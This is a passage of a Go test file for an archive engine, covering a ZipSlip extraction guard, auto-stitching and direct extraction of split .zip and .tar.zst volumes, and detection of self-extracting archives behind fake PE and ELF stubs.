	ew2, _ := aw.CreateEntry(ctx, vfs.EntryHeader{Path: "safe.txt", UncompressedSize: 2, Mode: 0o644})
	_, _ = ew2.Write([]byte("ok"))
	_ = ew2.Close()
	_ = aw.Close()
	_ = f.Close()

	malOut := filepath.Join(tmp, "mal_out")
	res, err := engine.ExecuteDirectFileExtract(ctx, malArc, engine.DirectExtractJob{
		BaseDestDir: malOut,
		UseSmartDir: true,
		WriterOpts:  security.RootWriterOptions{StrictThreats: false, FastOverwrite: true},
	})
	if err != nil {
		t.Fatalf("non-strict direct extract failed: %v", err)
	}
	if res.SkippedThreats != 1 {
		t.Fatalf("expected 1 skipped threat on direct extract, got %d", res.SkippedThreats)
	}
	if _, err := os.Stat(filepath.Join(tmp, "escape.txt")); !errors.Is(err, os.ErrNotExist) {
		t.Fatalf("ZipSlip file escaped staging directory!")
	}
}

func TestSplitVolumeAutoStitchingAndDirectExtract(t *testing.T) {
	ctx := context.Background()
	tmp := t.TempDir()

	srcDir := filepath.Join(tmp, "payload")
	if err := os.MkdirAll(filepath.Join(srcDir, "nested"), 0o755); err != nil {
		t.Fatal(err)
	}
	// Use deterministic xorshift64 high-entropy bytes so compressed archives reliably span >= 3 split volumes.
	fillHighEntropy := func(dst []byte, seed uint64) {
		x := seed
		for i := range dst {
			x ^= x << 13
			x ^= x >> 7
			x ^= x << 17
			dst[i] = byte(x)
		}
	}
	blobA := make([]byte, 96<<10)
	fillHighEntropy(blobA, 0x9e3779b97f4a7c15)
	blobB := make([]byte, 72<<10)
	fillHighEntropy(blobB, 0xbf58476d1ce4e5b9)
	if err := os.WriteFile(filepath.Join(srcDir, "chunk_a.bin"), blobA, 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(srcDir, "nested", "chunk_b.bin"), blobB, 0o644); err != nil {
		t.Fatal(err)
	}

	for _, ext := range []string{".zip", ".tar.zst"} {
		t.Run("split"+ext, func(t *testing.T) {
			outBase := filepath.Join(tmp, "bundle"+ext)
			packRes, err := engine.ExecutePack(ctx, engine.PackJob{
				OutputPath: outBase,
				Inputs:     []string{srcDir},
				WriteOpts: vfs.WriteOptions{
					Level:      1,
					SplitBytes: 48 << 10,
				},
			})
			if err != nil {
				t.Fatalf("split pack %s: %v", ext, err)
			}
			if len(packRes.OutputFiles) < 3 {
				t.Fatalf("expected >= 3 split volumes for %s, got %v", ext, packRes.OutputFiles)
			}

			// 1. Open from .001 AND from .002 — both must transparently stitch all parts.
			for _, openPath := range []string{packRes.OutputFiles[0], packRes.OutputFiles[1]} {
				sess := engine.NewSession()
				if err := sess.OpenRootFile(ctx, openPath, nil); err != nil {
					t.Fatalf("open split volume %s: %v", filepath.Base(openPath), err)
				}
				info, ok := sess.InspectPhysicalInfo(false)
				if !ok || !info.IsMultiVolume || info.VolumeCount != len(packRes.OutputFiles) {
					_ = sess.Close()
					t.Fatalf("expected multi-volume metadata (%d parts), got %+v", len(packRes.OutputFiles), info)
				}
				if writable, _, _ := sess.CanMutateInPlace(); writable {
					_ = sess.Close()
					t.Fatalf("multi-volume split archive must not be writable in-place")
				}
				entry, found := sess.FindEntryByPath("payload/nested/chunk_b.bin")
				if !found {
					_ = sess.Close()
					t.Fatalf("missing payload/nested/chunk_b.bin in stitched %s", ext)
				}
				got, _, _, rErr := sess.ReadEntryPreviewWithLimit(ctx, entry.ID, int64(len(blobB)+16))
				_ = sess.Close()
				if rErr != nil || !bytes.Equal(got, blobB) {
					t.Fatalf("stitched read mismatch for %s (%v, len=%d)", ext, rErr, len(got))
				}
			}

			// 2. Single-pass direct extract from .001 must reconstruct all files cleanly.
			extractDir := filepath.Join(tmp, "out_"+strings.TrimPrefix(ext, "."))
			if _, err := engine.ExecuteDirectFileExtract(ctx, packRes.OutputFiles[0], engine.DirectExtractJob{
				BaseDestDir: extractDir,
				UseSmartDir: true,
				WriterOpts:  security.RootWriterOptions{FastOverwrite: true},
			}); err != nil {
				t.Fatalf("direct extract split %s: %v", ext, err)
			}
			gotA, err := os.ReadFile(filepath.Join(extractDir, "payload", "chunk_a.bin"))
			if err != nil || !bytes.Equal(gotA, blobA) {
				t.Fatalf("direct extract chunk_a.bin mismatch: err=%v", err)
			}

			// 3. Removing middle volume (.002) must fail fast with vfs.ErrMissingVolume.
			if err := os.Remove(packRes.OutputFiles[1]); err != nil {
				t.Fatal(err)
			}
			sessGap := engine.NewSession()
			defer sessGap.Close()
			if err := sessGap.OpenRootFile(ctx, packRes.OutputFiles[0], nil); !errors.Is(err, vfs.ErrMissingVolume) {
				t.Fatalf("expected vfs.ErrMissingVolume when .002 is missing, got %v", err)
			}
		})
	}
}

func TestSelfExtractingSFXDetectionAndOpen(t *testing.T) {
	ctx := context.Background()
	tmp := t.TempDir()

	// Build a valid ZIP archive with a >2 KiB comment (exceeding the default 1 KiB ProbeContext trailer).
	var zipBuf bytes.Buffer
	aw, err := vfs.DefaultRegistry.Create(ctx, "zip", &zipBuf, vfs.WriteOptions{CodecID: "deflate", Level: 5})
	if err != nil {
		t.Fatal(err)
	}
	if err := aw.SetComment("SFX-COMMENT-" + strings.Repeat("Z", 3000)); err != nil {
		t.Fatal(err)
	}
	payload := []byte("hello from inside a PE self-extracting zip executable!\n")
	ew, err := aw.CreateEntry(ctx, vfs.EntryHeader{Path: "docs/readme.txt", UncompressedSize: int64(len(payload)), Mode: 0o644})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := ew.Write(payload); err != nil {
		t.Fatal(err)
	}
	_ = ew.Close()
	if err := aw.Close(); err != nil {
		t.Fatal(err)
	}

	// Prepend a 96 KiB fake Windows PE ("MZ") stub ahead of the ZIP archive.
	stub := make([]byte, 96<<10)
	stub[0], stub[1] = 'M', 'Z'
	sfxPath := filepath.Join(tmp, "installer.exe")
	sfxBytes := append(stub, zipBuf.Bytes()...)
	if err := os.WriteFile(sfxPath, sfxBytes, 0o644); err != nil {
		t.Fatal(err)
	}

	sess := engine.NewSession()
	defer sess.Close()
	if err := sess.OpenRootFile(ctx, sfxPath, nil); err != nil {
		t.Fatalf("open ZIP SFX executable: %v", err)
	}
	info, ok := sess.InspectPhysicalInfo(false)
	if !ok || !info.IsSFX || info.FormatID != "ZIP" {
		t.Fatalf("expected IsSFX=true FormatID=ZIP, got %+v", info)
	}
	entry, found := sess.FindEntryByPath("docs/readme.txt")
	if !found {
		t.Fatal("missing docs/readme.txt inside SFX archive")
	}
	got, _, _, err := sess.ReadEntryPreviewWithLimit(ctx, entry.ID, 4096)
	if err != nil || !bytes.Equal(got, payload) {
		t.Fatalf("SFX entry read mismatch: err=%v got=%q", err, string(got))
	}

	// Verify 7z and RAR drivers probe embedded signatures inside a 96 KiB ELF SFX stub.
	for _, tc := range []struct {
		driverID string
		magic    []byte
	}{
		{"7z", []byte{'7', 'z', 0xBC, 0xAF, 0x27, 0x1C}},
		{"rar", []byte{'R', 'a', 'r', '!', 0x1A, 0x07, 0x01, 0x00}},
	} {
		elfBuf := make([]byte, (96<<10)+64)
		copy(elfBuf[:4], []byte{0x7f, 'E', 'L', 'F'})
		copy(elfBuf[80<<10:], tc.magic)
		probe := vfs.BuildProbeContext("bundle.sfx", int64(len(elfBuf)), bytes.NewReader(elfBuf))
		drv, ok := vfs.DefaultRegistry.Driver(tc.driverID)
		if !ok {
			t.Fatalf("driver %s not registered", tc.driverID)
		}
		if score := drv.Probe(ctx, probe); score < 80 {
			t.Fatalf("expected %s SFX probe score >= 80, got %d", tc.driverID, score)
		}
	}
}
